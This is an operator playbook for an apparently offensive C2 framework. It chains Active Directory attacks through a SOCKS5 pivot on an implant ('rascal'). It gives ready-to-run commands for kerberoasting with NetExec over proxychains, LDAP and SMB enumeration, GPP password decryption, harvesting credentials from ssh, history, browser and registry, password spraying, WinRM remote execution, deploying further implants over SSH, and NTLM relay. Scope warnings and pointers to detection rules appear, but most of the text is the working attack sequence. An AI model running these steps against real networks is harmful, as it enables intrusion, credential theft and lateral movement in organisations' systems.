# Playbook 2 — AD Attack through the Mesh SOCKS5 Pivot

**Goal:** Perform Active Directory recon and lateral movement against an internal
network by tunneling all tool traffic (NetExec/`nxc`, impacket, Kerberos)
through a rascal foothold via SOCKS5 — the operator host never shows up directly
in the target network.

> ⚖️ Only within authorized scope. `spray`, `winrm`, `relayscan`/`relay` are
> **active and loud** — only within the agreed window.

---

## Prerequisites

- A connected rascal in the target network (`use <peerID>`).
- Credentials in env (`-env`), not on argv: e.g. `$RD_SMB_CRED`.
- Installed locally: `proxychains4`, NetExec (`nxc`), optionally impacket.

## Step 1 — Set up the pivot

```sh
use <internal-peerID>
socks start <internal-peerID>     # SOCKS5 through the mesh via this exit peer
socks status                      # port + metrics
```

## Step 2 — Configure tooling to use the pivot

```sh
proxy-env                         # SOCKS env variables to copy
proxy-config                     # ready-made proxychains / impacket / NetExec configs
krb5-config CORP.LOCAL 10.10.5.10 # krb5.conf for Kerberos-over-TCP (via SOCKS)
```

Then, on the operator host, through the tunnel:

```sh
proxychains -q nxc smb 10.10.5.0/24 -u <user> -p "$PW"    # PW from env, not history
proxychains -q nxc ldap dc01.corp.local -u <user> -p "$PW" --kerberoasting out.txt
```

## Step 3 — Read-only AD enumeration (quiet first)

Prefer the **built-in**, identify-only commands — they are quieter than external
tools and need no extra tunnel:

```sh
# Passive, zero-probe (Linux peer + CAP_NET_RAW): domain controllers via SRV/ARP
netintel arp dns

# Read-only AD enum: kerberoastable / AS-REP / delegation / trusts / LAPS
ldap dc01.corp.local <user> -env

# Orchestrated SMB recon: signing → auth → shares → risk verdict per host
recon smb 10.10.5.0/24 <user> -env

# Passive lateral targets without scanning (ARP cache, known_hosts, active conns)
discover
```

## Step 4 — Credential Access

```sh
# Decrypt GPP cpassword offline (MS14-025) — if a SYSVOL Groups.xml was found
gpp-decrypt -file groups.xml

# Collect local creds from the foothold (ssh/history/env/cloud; browser/registry = loud)
harvest
harvest full browser registry        # loud opt-ins, only when needed

# Search SMB shares in a targeted way (pass-the-hash via nthash possible)
netshare-search fs01 <user> -env      # subcommands: shares|ls|cat|get|tree|search
```

## Step 5 — Password Spraying (⚠ loud)

Lockout-aware, aborts when a lockout is imminent. Password **only** via
`$RD_SPRAY_PASSWORD`:

```sh
export RD_SPRAY_PASSWORD='Sommer2026!'
spray 10.10.5.0/24 users.txt -env
```

> Generates 4625 events. Expect the `detection/` SMB rules to fire — that's the
> intent in purple-team mode.

## Step 6 — Lateral Movement

```sh
# SMB-less remote exec over WinRM (NTLMv2) — active
winrm srv02.corp.local <user> -env whoami /all

# Or: roll out a new rascal via SSH, scope-gated (see Playbook 1;
# validate/deploy take <password|key:/path> — no -env)
deploy 10.10.5.30 svc-deploy key:/root/.ssh/deploy_key scope=10.10.5.0/24
```

## Step 7 — NTLM Relay (⚠ active, lab only)

```sh
relayscan dc01.corp.local fs01.corp.local     # signing/HTTP-NTLM/coercion recon
relay capture                                  # HTTP/SMB2 capture → target
relay status
```

---

## OpSec Order (quiet → loud)

1. `netintel` / `ldap` / `recon smb` / `discover` (read-only).
2. `harvest` / `gpp-decrypt` / `netshare-search` (local / targeted).
3. `winrm` / `deploy` (authenticated lateral).
4. `spray` / `relay*` (loud — last, tightest window).

## Rest-Gaps (honest)

- `relay`/`relayscan` are explicitly **not opsec-quiet** and lab-only.
- `netintel` is Linux-only (CAP_NET_RAW) and opportunistic — on fully switched
  segments, ARP only sees broadcast/its own port.

## Detection Pairing

- SMB spray/auth: the SMB recon/auth rules in `detection/`.
- Passive intel: `detection/sigma/passive_netintel_afpacket.yml` (host-side,
  since passive collection has no on-wire IOC).

➡ Continue with [Playbook 3 — LoTS Exfiltration](lots-exfiltration.md).
